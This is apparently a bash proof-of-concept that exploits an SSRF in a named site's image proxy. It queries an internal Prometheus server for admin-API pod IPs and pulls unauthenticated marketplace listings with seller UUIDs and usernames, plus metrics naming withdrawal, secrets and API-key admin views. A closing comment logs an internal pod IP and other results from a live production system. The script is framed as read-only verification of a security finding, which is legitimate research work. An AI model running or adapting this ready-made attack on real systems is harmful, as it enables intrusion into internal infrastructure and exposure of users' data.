#!/usr/bin/env bash
# monkeytilt-admin-api 匿名读面取证（经站点图片代理 GET-SSRF）
# 用法: bash mt_admin_api_probe.sh <proxy_base> <prom_host> [pod_ip]
#   proxy_base 例: https://tiltrips.com/cdn/images
#   prom_host  例: prometheus.mt-prod.ue2.monkeytilt.pro
# 全程只读 GET，不发送任何 POST/写请求。
set -u
PROXY="${1:?usage: $0 <proxy_base> <prom_host> [pod_ip]}"
PROM="${2:?prom host}"
IP="${3:-}"

u(){ openssl rand -hex 4; }   # 每次新 hash，避开 md5(url) 缓存

fetch(){ # $1 = 内网 http URL
  local enc
  enc=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$1")
  curl -sS --noproxy '*' -m "${2:-25}" -w '\n---HTTP:%{http_code} SIZE:%{size_download} TYPE:%{content_type}\n' \
    "$PROXY/$(u)/?url=$enc"
}

# ---------- 0) 定位 pod ----------
if [ -z "$IP" ]; then
  Q='kube_pod_info{namespace="mt-admin",created_by_name=~"monkeytilt-admin-api.*"}'
  QE=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$Q")
  echo "== 从 Prometheus 取 admin-api pod_ip =="
  curl -sS --noproxy '*' -m 25 "$PROXY/$(u)/?url=http%3A%2F%2F${PROM}%2Fapi%2Fv1%2Fquery%3Fquery%3D${QE}" \
   | python3 -c 'import sys,json
d=json.load(sys.stdin)
for s in d.get("data",{}).get("result",[]):
    m=s["metric"]; print(m.get("pod"), m.get("pod_ip"))'
  echo "选一个 IP 重跑本脚本： bash $0 $PROXY $PROM <pod_ip>"
  exit 0
fi

echo "== target pod $IP:8000 =="

echo; echo "== [1] 未鉴权全量挂单（卖家 UUID/username） =="
fetch "http://$IP:8000/api/v1/collectibles/marketplace/listings/?pageSize=2" 25 | tee /tmp/listings.out | head -c 1200
echo
python3 - <<'EOF' 2>/dev/null || true
import json,re
raw=open('/tmp/listings.out').read().split('\n---HTTP:')[0]
try:
    d=json.loads(raw)
    print('totalItems=',d.get('meta',{}).get('totalItems'))
    it=d.get('items',[{}])[0]
    print('sample seller=',it.get('seller'),'price=',it.get('price'),'mint=',it.get('mintNumber'))
except Exception as e:
    print('parse-fail:',e)
EOF

echo; echo "== [2] showcases / speculations =="
for ep in showcases speculations; do
  echo "-- $ep"
  fetch "http://$IP:8000/api/v1/collectibles/$ep/?pageSize=2" 25 | head -c 400; echo
done

echo; echo "== [3] /metrics → view 契约 =="
fetch "http://$IP:8000/metrics" 40 > /tmp/metrics.out
head -c 200 /tmp/metrics.out
grep -o '[a-z_]*_app_info{[^}]*}' /tmp/metrics.out | sort -u
echo "unique views: $(grep -o 'view="[^"]*"' /tmp/metrics.out | sort -u | wc -l)"
grep -oE 'view="[^"]*(withdrawal|payout|coinflow|gateway|buyback|shipment|adjustment|secrets|api-key)[^"]*"' /tmp/metrics.out | sort -u

echo; echo "== [4] 阴性对照：受鉴权保护的 shipments =="
fetch "http://$IP:8000/api/v1/collectibles/shipments/" 20 | head -c 200; echo
echo "期望 404 + ~7194B 掩码页（说明代理只透传上游 2xx，且该接口上游 403）"

# ---------- 2026-11-09 实测快照（task#61 / finding 606 复核）----------
# IP 10.3.119.100:8000，monkeytilt_app_info{debug="False",environment="prod",version="0.13.223"}
# listings?pageSize=2        -> 200, 1895B, application/json, meta.totalItems=5816
# showcases?pageSize=2       -> 200, 6055B, meta.totalItems=2834, items[].user{id,username}
# speculations?pageSize=2    -> 200, 30722B, meta.totalItems=22, items[].user{}
# /metrics                   -> 200, 356551B, text/plain; version=1.0.0, 99 个唯一 view
#   关键 view: api:payments:coinflow_withdraw_quote / coinflow_withdraw_bank_auth_session /
#              coinflow_withdraw_methods / gateway_withdraw / api:cashier_ext:native_withdrawal /
#              collectibles-api:buyback-sell(-batch) / shipment-list / pack-purchase-with-coinflow
# shipments/                 -> 404, 7194B（掩码）
# 注：finding 首验时同一 IP 的 /metrics 曾返回 ~322KB、约 500 个 view，含
#     admin_panel:withdrawal-queue、transaction-force-reverse-withdrawal、secrets-view、
#     api-key-create 等后台动作；2026-11-09 复核时该 Pod 已被滚动替换，admin_panel 组不再出现。
#     结论：admin_panel 组存在于 mt-admin 的其他 RS/应用，复现时须按 created_by_name 逐个探测，
#     不能拿单次 /metrics 缺失就否认历史观测。
